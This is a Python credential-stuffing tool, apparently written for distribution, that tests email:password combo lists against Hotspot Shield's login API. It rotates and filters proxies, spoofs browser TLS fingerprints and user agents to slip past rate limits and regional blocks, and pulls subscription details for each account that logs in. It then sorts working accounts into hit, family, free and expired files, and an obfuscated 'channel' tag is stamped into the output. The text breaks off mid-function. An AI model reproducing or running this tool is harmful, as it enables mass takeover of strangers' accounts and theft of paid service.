#!/usr/bin/env python3

import os, re, sys, time, uuid, random, threading, json
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
import tkinter as tk
from tkinter import filedialog

import requests, urllib3
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    import socks
    SOCKS_OK = True
except ImportError:
    SOCKS_OK = False

try:
    from curl_cffi import requests as curl_requests
    CURL_OK = True
except ImportError:
    CURL_OK = False

_C_MAP = (118, 87, 169, 174, 169, 168, 174, 179, 166, 191, 184, 137, 141, 136, 135)


def _c_step(idx):
    return idx * 4 + 9


def _resolve_channel():
    return "".join(chr((val ^ 0x2A) - _c_step(idx)) for idx, val in enumerate(_C_MAP))


CNN = _resolve_channel()

BASE = "https://origin.app.hotspotshield.com"
LOGIN_URL = BASE + "/api/user/login"
INFO_URL  = BASE + "/api/user/info"

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
]

TLS_CANDIDATES = ["chrome131", "chrome124", "chrome120", "chrome139", "chrome130",
                  "firefox133", "firefox128", "safari17_5"]
if CURL_OK:
    try:
        from curl_cffi.requests.impersonate import BrowserType
        _SUP = {str(getattr(v, "value", v)) for v in BrowserType}
        TLS_POOL = [t for t in TLS_CANDIDATES if t in _SUP] or ["chrome120"]
    except Exception:
        TLS_POOL = ["chrome120"]
else:
    TLS_POOL = []

TIMEOUT             = 25
PROXY_BAN_SECONDS   = 300
PROXY_BAN_THRESHOLD = 2
MAX_PROXY_RETRIES   = 5
RETRY_SLEEP_MIN     = 0.6
RETRY_SLEEP_MAX     = 1.8
POOL_DEAD_THRESHOLD = 2

RESULTS_DIR = os.path.join("results", "HOTSPOTSHIELD")
os.makedirs(RESULTS_DIR, exist_ok=True)

HITS_FILE       = os.path.join(RESULTS_DIR, "hits.txt")
FAMILY_FILE     = os.path.join(RESULTS_DIR, "family.txt")
FREE_FILE       = os.path.join(RESULTS_DIR, "free.txt")
EXPIRED_FILE    = os.path.join(RESULTS_DIR, "expired.txt")
LOCKED_FILE     = os.path.join(RESULTS_DIR, "locked.txt")
INVALID_FILE    = os.path.join(RESULTS_DIR, "invalid.txt")
ERR_FILE        = os.path.join(RESULTS_DIR, "errors.txt")
THROTTLED_FILE  = os.path.join(RESULTS_DIR, "throttled.txt")
UNCHECKED_FILE  = os.path.join(RESULTS_DIR, "unchecked_hotspotshield.txt")
LIVE_PROXY_FILE = os.path.join(RESULTS_DIR, "live_proxy.txt")
DEADPOOL_FILE   = os.path.join(RESULTS_DIR, "dead_pool.txt")
DEBUG_FILE      = os.path.join(RESULTS_DIR, "unk_debug.log")
FLUSH_EVERY     = 10

COUNTRY_NAMES = {
    "US":"United States","GB":"United Kingdom","CA":"Canada","AU":"Australia",
    "NZ":"New Zealand","DE":"Germany","FR":"France","IT":"Italy","ES":"Spain",
    "PT":"Portugal","NL":"Netherlands","BE":"Belgium","CH":"Switzerland",
    "AT":"Austria","SE":"Sweden","NO":"Norway","DK":"Denmark","FI":"Finland",
    "IE":"Ireland","PL":"Poland","CZ":"Czechia","GR":"Greece","TR":"Turkey",
    "RU":"Russia","UA":"Ukraine","RO":"Romania","HU":"Hungary","BG":"Bulgaria",
    "HR":"Croatia","SK":"Slovakia","SI":"Slovenia","RS":"Serbia","LT":"Lithuania",
    "LV":"Latvia","EE":"Estonia","IS":"Iceland","LU":"Luxembourg","MT":"Malta",
    "CY":"Cyprus","BR":"Brazil","MX":"Mexico","AR":"Argentina","CL":"Chile",
    "CO":"Colombia","PE":"Peru","VE":"Venezuela","EC":"Ecuador","UY":"Uruguay",
    "PY":"Paraguay","BO":"Bolivia","CR":"Costa Rica","PA":"Panama","GT":"Guatemala",
    "HN":"Honduras","SV":"El Salvador","NI":"Nicaragua","DO":"Dominican Republic",
    "CU":"Cuba","JM":"Jamaica","TT":"Trinidad and Tobago","IN":"India","PK":"Pakistan",
    "BD":"Bangladesh","LK":"Sri Lanka","NP":"Nepal","BT":"Bhutan","MV":"Maldives",
    "AF":"Afghanistan","CN":"China","JP":"Japan","KR":"South Korea","TW":"Taiwan",
    "HK":"Hong Kong","MO":"Macau","SG":"Singapore","MY":"Malaysia","ID":"Indonesia",
    "TH":"Thailand","VN":"Vietnam","PH":"Philippines","KH":"Cambodia","LA":"Laos",
    "MM":"Myanmar","BN":"Brunei","MN":"Mongolia","AE":"United Arab Emirates",
    "SA":"Saudi Arabia","QA":"Qatar","KW":"Kuwait","BH":"Bahrain","OM":"Oman",
    "YE":"Yemen","IQ":"Iraq","IR":"Iran","IL":"Israel","JO":"Jordan","LB":"Lebanon",
    "SY":"Syria","PS":"Palestine","EG":"Egypt","MA":"Morocco","DZ":"Algeria",
    "TN":"Tunisia","LY":"Libya","SD":"Sudan","ET":"Ethiopia","KE":"Kenya",
    "NG":"Nigeria","GH":"Ghana","ZA":"South Africa","TZ":"Tanzania","UG":"Uganda",
    "RW":"Rwanda","SN":"Senegal","CI":"Ivory Coast","CM":"Cameroon","ZW":"Zimbabwe",
    "ZM":"Zambia","AO":"Angola","MZ":"Mozambique","MG":"Madagascar","MU":"Mauritius",
}

EMAIL_RX = re.compile(r'^[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}$')

_USE_COLOR = sys.stdout.isatty() or os.environ.get("TERM") in (
    "xterm", "xterm-256color", "screen")

if _USE_COLOR:
    RST    = "\033[0m"
    BOLD   = "\033[1m"
    DIM    = "\033[2m"
    GREEN  = "\033[38;5;46m"
    LGREEN = "\033[38;5;120m"
    RED    = "\033[38;5;203m"
    YEL    = "\033[38;5;220m"
    CYAN   = "\033[38;5;51m"
    MAG    = "\033[38;5;213m"
    GREY   = "\033[38;5;245m"
else:
    RST = BOLD = DIM = GREEN = LGREEN = RED = YEL = CYAN = MAG = GREY = ""


def c(t, color): return f"{color}{t}{RST}"


def flag_emoji(code):
    if not code or len(code) != 2 or not code.isalpha():
        return "🏳"
    return "".join(chr(0x1F1E6 + ord(ch.upper()) - ord("A")) for ch in code)


def country_full(code):
    code = (code or "").strip().upper()
    if not code or code in ("N/A", "UNKNOWN", "??", "--", "-"):
        return "Unknown 🏳"
    if code in COUNTRY_NAMES:
        return f"{COUNTRY_NAMES[code]} {flag_emoji(code)}"
    return f"{code} {flag_emoji(code)}"


def rand_ua(): return random.choice(USER_AGENTS)


def clear_screen():
    try:
        os.system("cls" if os.name == "nt" else "clear")
    except Exception:
        print("\n" * 3)


def banner():
    clear_screen()
    print()
    print(c("  ╔══════════════════════════════════════════════════════════╗", GREEN))
    print(c("  ║", GREEN) + c("  ██╗  ██╗ ██████╗ ███████╗██████╗  ██████╗ ████████╗", CYAN) + c("║", GREEN))
    print(c("  ║", GREEN) + c("  ██║  ██║██╔═══██╗██╔════╝██╔══██╗██╔═══██╗╚══██╔══╝", CYAN) + c("║", GREEN))
    print(c("  ║", GREEN) + c("  ███████║██║   ██║███████╗██████╔╝██║   ██║   ██║   ", CYAN) + c("║", GREEN))
    print(c("  ║", GREEN) + c("  ██╔══██║██║   ██║╚════██║██╔═══╝ ██║   ██║   ██║   ", CYAN) + c("║", GREEN))
    print(c("  ║", GREEN) + c("  ██║  ██║╚██████╔╝███████║██║     ╚██████╔╝   ██║   ", CYAN) + c("║", GREEN))
    print(c("  ║", GREEN) + c("  ╚═╝  ╚═╝ ╚═════╝ ╚══════╝╚═╝      ╚═════╝    ╚═╝   ", CYAN) + c("║", GREEN))
    print(c("  ║", GREEN) + c("             S H I E L D   ·   C H E C K E R", LGREEN) + c("       ║", GREEN))
    print(c("  ╠══════════════════════════════════════════════════════════╣", GREEN))
    print(c("  ║", GREEN) + c(f"     Channel: {CNN}", CYAN).ljust(67) + c("║", GREEN))
    print(c("  ║", GREEN) + c("     socks:", GREY) + c(f"{'yes' if SOCKS_OK else 'no '}", CYAN) + c("                                          ║", GREEN))
    print(c("  ║", GREEN) + c("     curl-cffi:", GREY) + c(f"{'yes' if CURL_OK else 'no '}", CYAN) + c("                                      ║", GREEN))
    print(c("  ║", GREEN) + c("     tls pool :", GREY) + c(f"{len(TLS_POOL)} impersonations" if TLS_POOL else "requests only", CYAN) + c("                        ║", GREEN))
    print(c("  ╚══════════════════════════════════════════════════════════╝", GREEN))
    print()
    if not CURL_OK:
        print(c("  [!] curl-cffi not installed — some regions block plain TLS", YEL))
        print(c("      fix: pip install curl-cffi", YEL))
        print()


def ask(prompt, default=None):
    shown = c(prompt, LGREEN)
    if default is not None:
        shown += c(f" [{default}]", GREY)
    shown += c(" : ", GREEN)
    try:
        val = input("  " + shown).strip()
    except (EOFError, KeyboardInterrupt):
        print()
        sys.exit(0)
    return val if val else default


def select_db_file():
    root = tk.Tk()
    root.withdraw()
    root.attributes("-topmost", True)
    file_path = filedialog.askopenfilename(
        title="[SELECT COMBO]",
        filetypes=[("Text Files", "*.txt"), ("All Files", "*.*")]
    )
    root.destroy()
    return file_path


class TopStatus:
    W = 66

    def __init__(self, total, proxy_count):
        self.total = total
        self.proxy_count = proxy_count
        self.checked = 0
        self.hits = 0
        self.family = 0
        self.free = 0
        self.expired = 0
        self.locked = 0
        self.bad = 0
        self.err = 0
        self.start = time.time()
        self.lock = threading.Lock()
        self.enabled = sys.stdout.isatty()

    def _status_line(self):
        el = time.time() - self.start
        cps = self.checked / max(el, 1e-3)
        return (
            f"  [LIVE] {self.checked}/{self.total} "
            f"| hits: {self.hits} "
            f"| fam: {self.family} "
            f"| free: {self.free} "
            f"| exp: {self.expired} "
            f"| lock: {self.locked} "
            f"| bad: {self.bad} "
            f"| err: {self.err} "
            f"| {cps:.1f}/s | {int(el)}s"
        )

    def draw_initial(self):
        if not self.enabled:
            return
        print(c(self._status_line(), GREY))
        sys.stdout.flush()

    def _redraw(self):
        if not self.enabled:
            return
        sys.stdout.write("\r\033[K" + c(self._status_line(), GREY))
        sys.stdout.flush()

    def bump(self, label):
        with self.lock:
            self.checked += 1
            if label == "HIT":           self.hits += 1
            elif label == "HIT_FAMILY":  self.family += 1
            elif label == "HIT_FREE":    self.free += 1
            elif label == "HIT_EXPIRED": self.expired += 1
            elif label == "LOCKED":      self.locked += 1
            elif label == "BAD":         self.bad += 1
            elif label in ("ERR", "THROTTLED", "MALFORMED"): self.err += 1
            self._redraw()

    def emit(self, text, color=None):
        with self.lock:
            line = c(text, color) if color else text
            if self.enabled:
                sys.stdout.write("\r\033[K" + line + "\n" + c(self._status_line(), GREY))
                sys.stdout.flush()
            else:
                print(line)


def load_lines(p):
    p = p.strip().strip('"').strip("'")
    if not p or not os.path.exists(p):
        return []
    with open(p, encoding="utf-8", errors="ignore") as f:
        return [l.strip() for l in f if l.strip() and not l.startswith("#")]


def parse_combo(combo):
    for d in (":", "|", ";"):
        if d in combo:
            a, _, b = combo.partition(d)
            return a.strip(), b.strip()
    return combo, ""


def norm_proxy(p):
    if not p:
        return None
    p = p.strip()
    if not p:
        return None
    if "://" in p:
        return p

    scheme = "http"
    if "@" in p:
        auth, _, hostport = p.rpartition("@")
        parts = hostport.split(":")
        if len(parts) >= 2 and parts[1] in ("1080", "9050", "10808"):
            scheme = "socks5"
        return f"{scheme}://{auth}@{hostport}"

    parts = p.split(":")
    if len(parts) == 2:
        host, port = parts
        if port in ("1080", "9050", "10808"):
            scheme = "socks5"
        return f"{scheme}://{host}:{port}"
    if len(parts) == 4:
        host, port, user, pwd = parts
        if port in ("1080", "9050", "10808"):
            scheme = "socks5"
        return f"{scheme}://{user}:{pwd}@{host}:{port}"
    if len(parts) > 4:
        host, port, user = parts[0], parts[1], parts[2]
        pwd = ":".join(parts[3:])
        if port in ("1080", "9050", "10808"):
            scheme = "socks5"
        return f"{scheme}://{user}:{pwd}@{host}:{port}"
    return f"{scheme}://{p}"


class ProxyPool:
    def __init__(self, proxy_list):
        self.proxy_list = list(proxy_list)
        self._state = {}
        self._lock = threading.Lock()
        self._i = 0

    def next(self):
        if not self.proxy_list:
            return None, None
        now = time.time()
        n = len(self.proxy_list)
        with self._lock:
            for _ in range(n):
                p = self.proxy_list[self._i % n]
                self._i += 1
                st = self._state.get(p)
                if st and st["until"] > now:
                    continue
                return {"http": p, "https": p}, p
            p = self.proxy_list[self._i % n]
            self._i += 1
            return {"http": p, "https": p}, p

    def report_throttle(self, proxy):
        if not proxy:
            return
        with self._lock:
            st = self._state.setdefault(proxy, {"fails": 0, "until": 0.0})
            st["fails"] += 1
            if st["fails"] >= PROXY_BAN_THRESHOLD:
                st["until"] = time.time() + PROXY_BAN_SECONDS

    def report_success(self, proxy):
        if not proxy:
            return
        with self._lock:
            st = self._state.get(proxy)
            if st:
                st["fails"] = 0
                st["until"] = 0.0

    def healthy_count(self):
        now = time.time()
        with self._lock:
            return sum(1 for p in self.proxy_list
                       if (self._state.get(p) or {}).get("until", 0.0) <= now)

    def banned_count(self):
        return len(self.proxy_list) - self.healthy_count()


def load_proxies(path):
    out = []
    if not path or not os.path.exists(path):
        return out
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            np = norm_proxy(line)
            if np:
                out.append(np)
    return out


class ComboTracker:
    def __init__(self, source_path, dest_path=UNCHECKED_FILE):
        self.dest = dest_path
        self.lock = threading.Lock()
        self.pending = 0
        self.remaining = set()

        if os.path.abspath(source_path) != os.path.abspath(dest_path):
            if os.path.exists(dest_path):
                try:
                    os.remove(dest_path)
                except OSError:
                    pass
            with open(source_path, "r", encoding="utf-8", errors="ignore") as fi, \
                 open(dest_path, "w", encoding="utf-8") as fo:
                for line in fi:
                    line = line.strip()
                    if line and not line.startswith("#"):
                        fo.write(line + "\n")

        with open(dest_path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line:
                    self.remaining.add(line)

    def snapshot(self):
        with self.lock:
            return list(self.remaining)

    def remove(self, line):
        with self.lock:
            if line not in self.remaining:
                return
            self.remaining.discard(line)
            self.pending += 1
            if self.pending >= FLUSH_EVERY:
                self._flush_locked()

    def _flush_locked(self):
        tmp = self.dest + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            for l in self.remaining:
                f.write(l + "\n")
        os.replace(tmp, self.dest)
        self.pending = 0

    def flush(self):
        with self.lock:
            self._flush_locked()


def make_session(proxy):
    if CURL_OK and TLS_POOL:
        imp = random.choice(TLS_POOL)
        try:
            s = curl_requests.Session(impersonate=imp)
        except Exception:
            try:
                s = curl_requests.Session(impersonate="chrome131")
            except Exception:
                s = curl_requests.Session()
    elif CURL_OK:
        s = curl_requests.Session()
    else:
        s = requests.Session()
        retry = Retry(total=0, connect=0, read=0, status=0,
                      allowed_methods=frozenset(["GET", "POST"]))
        adapter = HTTPAdapter(max_retries=retry, pool_connections=64,
                              pool_maxsize=64, pool_block=False)
        s.mount("https://", adapter)
        s.mount("http://", adapter)

    if proxy:
        s.proxies = proxy
    try:
        s.verify = False
    except Exception:
        pass
    try:
        s.cookies.clear()
    except Exception:
        pass

    s.headers.update({
        "user-agent": rand_ua(),
        "accept": "application/json, text/plain, */*",
        "accept-language": "en-US,en;q=0.5",
        "origin": "https://app.hotspotshield.com",
        "referer": "https://app.hotspotshield.com/sign-in",
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
    })
    return s


def diagnostic():
    print(c("\n  ─── DIAGNOSTIC (direct, no proxy) ───", CYAN))
    try:
        if CURL_OK:
            sess = curl_requests.Session(impersonate="chrome")
        else:
            sess = requests.Session()
        sess.verify = False

        r = sess.post(LOGIN_URL,
            data={"login": "diag@diag.invalid", "password": "x"},
            headers={
                "user-agent": rand_ua(),
                "accept": "application/json, text/plain, */*",
                "content-type": "application/x-www-form-urlencoded",
                "origin": "https://app.hotspotshield.com",
                "referer": "https://app.hotspotshield.com/sign-in",
            },
            timeout=15)
    except requests.exceptions.SSLError:
        print(c("  ! SSL blocked — proxy required", YEL))
        return True
    except requests.exceptions.ConnectTimeout:
        print(c("  ✗ connect timeout — network/DNS/geo block", RED))
        return False
    except Exception as e:
        print(c(f"  ✗ {type(e).__name__}: {str(e)[:60]}", RED))
        return False

    print(f"  {c('status', GREY)} : {c(str(r.status_code), LGREEN)}")
    body = (r.text or "")[:160]
    print(f"  {c('body', GREY)}   : {c(body, GREY)}")

    low = body.lower()
    if '"status":false' in low or 'incorrect' in low or 'invalid' in low:
        print(c("  ✓ endpoint OK (login rejected is expected)", GREEN))
        return True
    if r.status_code == 429:
        print(c("  ! rate limited — proceed cautiously", YEL))
        return True
    if r.status_code in (200, 400, 401, 422):
        print(c("  ✓ endpoint reachable", GREEN))
        return True
    print(c("  ✗ unexpected response", RED))
    return False


def filter_proxies(proxy_list, threads=200):
    if not proxy_list:
        return []
    print(c(f"\n  ─── FILTERING {len(proxy_list)} PROXY ───", CYAN))
    TEST_URL = "http://api.ipify.org"
    live, lock = [], threading.Lock()

    def test(proxy):
        try:
            r = requests.get(TEST_URL,
                proxies={"http": proxy, "https": proxy},
                timeout=8, verify=False,
                headers={"user-agent": rand_ua()})
            if r.status_code == 200 and len(r.text) < 50:
                with lock:
                    live.append(proxy)
                    if len(live) % 10 == 0:
                        print(c(f"  ✓ {len(live)} live...", LGREEN))
        except Exception:
            pass

    def worker(lst):
        for p in lst:
            test(p)

    chunks = [proxy_list[i::threads] for i in range(threads)]
    ts = [threading.Thread(target=worker, args=(ch,), daemon=True)
          for ch in chunks if ch]
    for t in ts: t.start()
    for t in ts: t.join()

    print(c(f"  → {len(live)}/{len(proxy_list)} live", LGREEN))
    if live:
        try:
            with open(LIVE_PROXY_FILE, "w", encoding="utf-8") as f:
                f.write("\n".join(live) + "\n")
            print(c(f"  → saved to {LIVE_PROXY_FILE}", GREY))
        except Exception:
            pass
    return live


def do_check(email, password, proxy):
    sess = make_session(proxy)

    try:
        r = sess.post(LOGIN_URL,
            data={"login": email, "password": password},
            headers={"content-type": "application/x-www-form-urlencoded"},
            timeout=TIMEOUT, allow_redirects=False)
    except requests.exceptions.ProxyError:
        return ("error", "net:ProxyError")
    except requests.exceptions.SSLError:
        return ("regional_ssl", "tls_blocked")
    except requests.exceptions.ConnectTimeout:
        return ("error", "net:ConnectTimeout")
    except requests.exceptions.ReadTimeout:
        return ("error", "net:ReadTimeout")
    except requests.exceptions.ConnectionError:
        return ("error", "net:ConnectionError")
    except Exception as e:
        return ("error", f"net:{type(e).__name__}")

    if r.status_code == 429:
        return ("throttled", "login_429")
    if r.status_code >= 500:
        return ("error", f"login_{r.status_code}")

    txt = r.text or ""
    low = txt.lower()

    if "error_max_attempts" in low or "max_attempts" in low:
        return ("locked", "max_attempts")
    if '"captcha":true' in txt or "recaptcha" in low:
        return ("error", "captcha")
    if '"status":false' in txt:
        if "login/pwd incorrect" in low or "invalid" in low or "incorrect" in low:
            return ("invalid", "wrong_password")
        return ("invalid", "login_rejected")
    if '"status":true' not in txt:
        return ("error", f"login_unexpected_{r.status_code}")

    info = {}
    try:
        r2 = sess.get(INFO_URL,
            headers={
                "accept": "application/json, text/plain, */*",
                "origin": "https://hotspotshield.aura.com",
                "referer": "https://hotspotshield.aura.com/sign-in",
            },
            timeout=TIMEOUT, allow_redirects=False)
        if r2.status_code == 200:
            try:
                info = r2.json() or {}
            except Exception:
                info = {}
    except requests.exceptions.SSLError:
        return ("regional_ssl", "tls_blocked_info")
    except Exception as e:
        return ("error", f"info:{type(e).__name__}")

    if not info:
        return ("error", "no_user_info")

    data = info.get("data") if isinstance(info.get("data"), dict) else info
    membership = data.get("membership") or {}
    family = data.get("familyPlan") or {}

    plan          = membership.get("plan") or ""
    active_before = membership.get("activeBefore") or ""
    cancel_type   = membership.get("cancelType")
    is_expired    = bool(data.get("isExpired", False))
    is_trial      = bool(data.get("isTrial", False))
    is_basic      = (plan.lower() == "basic") if plan else False
    is_fam_mgr    = bool(family.get("isFamilyManager", False))
    is_fam_mem    = bool(family.get("isFamilyMember", False))
    username      = data.get("login") or ""
    email_real    = data.get("email") or ""
    country       = data.get("country") or ""

    expiry = active_before.split("T")[0] if active_before and "T" in active_before else active_before

    days_left = ""
    if expiry and expiry != "1970-01-01":
        try:
            d = datetime.strptime(expiry, "%Y-%m-%d")
            days_left = str((d - datetime.now()).days)
        except Exception:
            days_left = "N/A"
    elif expiry == "1970-01-01":
        days_left = "free-tier"

    if is_fam_mgr:
        verdict = "family"
    elif is_basic and not is_trial:
        verdict = "free"
    elif is_expired:
        verdict = "expired"
    else:
        verdict = "hit"

    payload = {
        "email": email,
        "username": username,
        "email_real": email_real,
        "plan": plan,
        "expiry": expiry,
        "days_left": days_left,
        "country": country,
        "is_expired": is_expired,
        "is_trial": is_trial,
        "is_basic": is_basic,
        "cancel_type": cancel_type,
        "is_family_manager": is_fam_mgr,
        "is_family_member": is_fam_mem,
        "verdict": verdict,
    }

    if verdict == "family":
        return ("family", payload)
    if verdict == "free":
        return ("free", payload)
    if verdict == "expired":
        return ("expired", payload)
    return ("hit", payload)


def process(pool, combo, timeout):
    if ":" not in combo:
        return combo, "MALFORMED", {}

    email, password = parse_combo(combo)
    if not password or not EMAIL_RX.match(email):
        return combo, "MALFORMED", {}

    last_kind, last_info = "error", {}
    for _attempt in range(MAX_PROXY_RETRIES):
        proxy_dict, proxy_id = pool.next()
        cat, info = do_check(email, password, proxy_dict)

        if cat == "hit":
            pool.report_success(proxy_id)
            return combo, "HIT", info or {}
        if cat == "family":
            pool.report_success(proxy_id)
            return combo, "HIT_FAMILY", info or {}
        if cat == "free":
            pool.report_success(proxy_id)
            return combo, "HIT_FREE", info or {}
        if cat == "expired":
            pool.report_success(proxy_id)
            return combo, "HIT_EXPIRED", info or {}
        if cat == "locked":
            pool.report_success(proxy_id)
            return combo, "LOCKED", info or {}
        if cat == "invalid":
            pool.report_success(proxy_id)
            return combo, "BAD", info or {}

        if cat == "throttled":
            pool.report_throttle(proxy_id)
            last_kind, last_info = "throttled", info
            time.sleep(random.uniform(RETRY_SLEEP_MIN, RETRY_SLEEP_MAX))
            continue
        if cat == "regional_ssl":
            pool.report_throttle(proxy_id)
            last_kind, last_info = "regional_ssl", info
            time.sleep(random.uniform(RETRY_SLEEP_MIN * 2, RETRY_SLEEP_MAX * 2))
            continue

        pool.report_throttle(proxy_id)
        last_kind, last_info = cat, info
        time.sleep(random.uniform(RETRY_SLEEP_MIN, RETRY_SLEEP_MAX))

    try:
        with open(DEBUG_FILE, "a", encoding="utf-8") as f:
            f.write(f"----- {datetime.now().isoformat()} -----\n")
            f.write(f"combo: {combo}\nlast: {last_kind} {last_info}\n\n")
    except Exception:
        pass

    if last_kind == "throttled":
        return combo, "THROTTLED", last_info
    return combo, "ERR", last_info


def _safe(v):
    if v is None or v == "":
        return "-"
    return str(v).replace("|", "¦").replace("\t", " ").replace("\n", " ")


def hit_line(combo, label, info):
    base = (
        f"{combo} | "
        f"Plan = {_safe(info.get('plan'))} | "
        f"Expiry = {_safe(info.get('expiry'))} | "
        f"Days = {_safe(info.get('days_left'))} | "
        f"Trial = {str(info.get('is_trial', False)).lower()} | "
        f"Country = {country_full(info.get('country', ''))} | "
        f"FamilyMgr = {str(info.get('is_family_manager', False)).lower()} | "
        f"FamilyMem = {str(info.get('is_family_member', False)).lower()}"
    )
    if label == "HIT_EXPIRED":
        base += " | expired = yes"
    return base + f" | Channel = {CNN}"


def main():
    global TIMEOUT

    banner()

    if not diagnostic():
        print(c("\n  [!] diagnostic failed — fix that first, then rerun", RED))
        return

    print(c("[*] Selecione a combo list...", LGREEN))
    combo_path = select_db_file()
    if not combo_path:
        print(c("[x] Ação abortada pelo usuário.", RED))
        return
    print(c(f"[+] Combo alvo: {combo_path}", GREEN))

    proxy_path = ask("proxy file (enter = direct / vpn)", default="")

    default_threads = "10" if (os.environ.get("TERMUX_VERSION") or "ANDROID_ROOT" in os.environ) else "20"
    t_raw = ask("threads", default=default_threads)
    try:
        threads = max(1, int(t_raw))
    except ValueError:
        threads = int(default_threads)

    tmo_raw = ask("timeout (min 10)", default=str(TIMEOUT))
    try:
        TIMEOUT = int(tmo_raw)
        if TIMEOUT < 10:
            TIMEOUT = 10
    except ValueError:
        TIMEOUT = 25

    tracker = ComboTracker(combo_path, UNCHECKED_FILE)
    combos = tracker.snapshot()
    if not combos:
        print(c("   ! no combos staged, exiting", RED))
        return

    proxy_list = []
    direct = True

    if proxy_path:
        raw_proxy = load_proxies(proxy_path)

        if not SOCKS_OK:
            pre = len(raw_proxy)
            raw_proxy = [p for p in raw_proxy if not p.startswith("socks")]
            if len(raw_proxy) < pre:
                print(c(f"  [!] {pre-len(raw_proxy)} socks5 skipped (pip install requests[socks])", YEL))

        if raw_proxy:
            filt_raw = ask("filter proxy? (1=yes 0=no)", default="1")
            try:
                filt = int(filt_raw)
            except ValueError:
                filt = 1

            if filt:
                raw_proxy = filter_proxies(raw_proxy)
                if not raw_proxy:
                    print(c("  [!] no live proxy — switching to DIRECT", YEL))
                else:
                    proxy_list = raw_proxy
                    direct = False
            else:
                proxy_list = raw_proxy
                direct = False

    pool = ProxyPool(proxy_list)

    print()
    print(c("  ┌──────────────────────────────────────────────┐", GREY))
    print(c("  │", GREY) + f"  staged  : {c(UNCHECKED_FILE, LGREEN):<34}" + c("│", GREY))
    print(c("  │", GREY) + f"  combos  : {c(str(len(combos)), LGREEN):<34}" + c("│", GREY))
    print(c("  │", GREY) + f"  threads : {c(str(threads), LGREEN):<34}" + c("│", GREY))
    mode = "direct / vpn" if direct else f"{len(proxy_list)} proxy"
    print(c("  │", GREY) + f"  proxy   : {c(mode, LGREEN):<34}" + c("│", GREY))
    print(c("  │", GREY) + f"  tls     : {c(f'{len(TLS_POOL)} pool' if TLS_POOL else 'requests', LGREEN):<34}" + c("│", GREY))
    print(c("  │", GREY) + f"  channel : {c(CNN, CYAN):<34}" + c("│", GREY))
    print(c("  └──────────────────────────────────────────────┘", GREY))
    print()

    status = TopStatus(total=len(combos), proxy_count=len(proxy_list))
    status.draw_initial()

    hits, checked, start = [], 0, time.time()

    try:
        with ThreadPoolExecutor(max_workers=threads) as ex:
            futures = {ex.submit(process, pool, combo, TIMEOUT): combo for combo in combos}
            for fut in as_completed(futures):
                combo, label, info = fut.result()
                checked += 1
                status.bump(label)
                tracker.remove(combo)

                if label == "HIT":
                    hits.append(combo)
                    line = hit_line(combo, "HIT", info)
                    status.emit("  [HIT] " + line, LGREEN)
                    try:
                        with open(HITS_FILE, "a", encoding="utf-8") as out:
                            out.write(line + "\n")
                    except Exception:
                        pass
                elif label == "HIT_FAMILY":
                    hits.append(combo)
                    line = hit_line(combo, "HIT_FAMILY", info)
                    status.emit("  [FAMILY] " + line, GREEN)
                    try:
                        with open(FAMILY_FILE, "a", encoding="utf-8") as out:
                            out.write(line + "\n")
                    except Exception:
                        pass
                elif label == "HIT_FREE":
                    line = hit_line(combo, "HIT_FREE", info)
                    status.emit("  [FREE] " + line, CYAN)
                    try:
                        with open(FREE_FILE, "a", encoding="utf-8") as out:
                            out.write(line + "\n")
                    except Exception:
                        pass
                elif label == "HIT_EXPIRED":
                    line = hit_line(combo, "HIT_EXPIRED", info)
                    status.emit("  [EXP] " + line, YEL)
                    try:
                        with open(EXPIRED_FILE, "a", encoding="utf-8") as out:
                            out.write(line + "\n")
                    except Exception:
                        pass
                elif label == "LOCKED":
                    reason = (info or {}).get("reason") if isinstance(info, dict) else info
                    status.emit(f"  [LOCKED] {combo} | {reason or 'max_attempts'}", MAG)
                    try:
                        with open(LOCKED_FILE, "a", encoding="utf-8") as f:
                            f.write(combo + "\n")
                    except Exception:
                        pass
                elif label == "BAD":
                    reason = info if isinstance(info, str) else (info or {}).get("reason", "bad")
                    status.emit(f"  [BAD] {combo} | {reason}", RED)
                    try:
                        with open(INVALID_FILE, "a", encoding="utf-8") as f:
                            f.write(f"{combo}\t{reason}\n")
                    except Exception:
                        pass
                elif label == "THROTTLED":
                    status.emit("  [RATE] " + combo, YEL)
                    try:
                        with open(THROTTLED_FILE, "a", encoding="utf-8") as f:
                            f.write(combo + "\n")
                    except Exception:
                        pass
                elif label == "MALFORMED":
                    status.emit("  [BAD] " + combo + " | malformed", RED)
                    try:
                        with open(INVALID_FILE, "a", encoding="utf-8") as f:
                            f.write(combo + "\tmalformed\n")
                    except Exception:
                        pass
                else:
                    reason = info if isinstance(info, str) else (info or {}).get("reason", "err")
                    status.emit(f"  [ERR] {combo} | {reason or '?'}", YEL)
                    try:
                        with open(ERR_FILE, "a", encoding="utf-8") as f:
                            f.write(f"{combo}\t{reason or '?'}\n")
                    except Exception:
                        pass

                if proxy_list and pool.healthy_count() < POOL_DEAD_THRESHOLD:
                    print()
                    print(c(f"  ⚠ pool exhausted — healthy {pool.healthy_count()}/{len(proxy_list)}. "
                            f"remaining combos stay in {UNCHECKED_FILE}.", YEL))
                    for f in futures:
                        f.cancel()
                    break
    finally:
        tracker.flush()

    elapsed = time.time() - start
    remaining = len(tracker.snapshot())
    healthy = pool.healthy_count() if proxy_list else 0

    if proxy_list and pool.banned_count() > 0:
        try:
